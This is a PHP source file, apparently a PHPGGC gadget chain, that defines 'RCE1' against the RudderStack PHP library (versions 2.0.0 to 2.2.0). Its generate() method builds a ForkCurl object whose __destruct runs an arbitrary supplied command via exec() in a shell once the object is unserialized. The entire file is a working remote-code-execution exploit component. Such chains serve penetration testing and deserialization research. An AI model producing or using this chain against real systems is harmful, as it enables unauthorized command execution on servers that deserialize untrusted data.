<?php

namespace GadgetChain\RudderStack;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '2.0.0 <= 2.2.0';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through exec() in a POSIX shell and its output is not returned. It runs once, no exception is thrown and no request is sent.';

    public function generate(array $parameters)
    {
        return new \Rudder\Consumer\ForkCurl($parameters['command']);
    }
}
